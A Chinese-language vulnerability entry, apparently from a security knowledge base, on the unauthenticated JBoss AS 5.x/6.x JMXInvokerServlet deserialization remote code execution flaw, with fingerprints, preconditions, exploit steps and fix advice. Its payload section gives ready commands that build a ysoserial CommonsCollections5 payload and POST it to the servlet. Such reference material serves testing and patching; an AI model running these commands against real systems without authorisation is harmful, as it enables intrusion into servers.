---
title: JBoss JMXInvokerServlet 反序列化RCE漏洞
severity: critical
product: jboss
versions: 5.x, 6.x
ports: 8080
keywords: JBOSS-JMXINVOKERSERVLET-DESERIALIZATION, rce, deserialization, 无需认证, JBoss, AS, JMX, jboss
entry: 使用 ysoserial 或 DeserializeExploit 生成 payload
verified: false
sources: WgpSec AboutSecurity · Vuln/middleware/jboss/JBOSS-JMXINVOKERSERVLET-DESERIALIZATION.md
---

## 指纹

- JBoss
- AS
- JMX

## 漏洞描述

JBoss AS 5.x/6.x 中 /invoker/JMXInvokerServlet 接口读取用户传入的对象，结合 Apache Commons Collections 可执行任意代码。

## 影响版本

- JBoss AS 5.x
- JBoss AS 6.x

## 前置条件

- 无需认证
- 可访问 /invoker/JMXInvokerServlet 接口

## 利用步骤

1. 使用 ysoserial 或 DeserializeExploit 生成 payload
2. 发送 payload 到 /invoker/JMXInvokerServlet 接口

## Payload

```bash
# 使用 ysoserial 生成
java -jar ysoserial.jar CommonsCollections5 "touch /tmp/success" > poc.ser

# 发送
curl -X POST --data-binary @poc.ser "http://target:8080/invoker/JMXInvokerServlet"

# 或使用 DeserializeExploit.jar
java -jar DeserializeExploit.jar target:8080 CommonsCollections5 "id"
```

## 验证方法

```bash
# 检查命令执行结果
```

## 修复建议

1. 升级 JBoss AS 至最新版本
2. 升级 commons-collections 版本
3. 禁用 JMX Invoker Servlet

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/middleware/jboss/JBOSS-JMXINVOKERSERVLET-DESERIALIZATION.md`
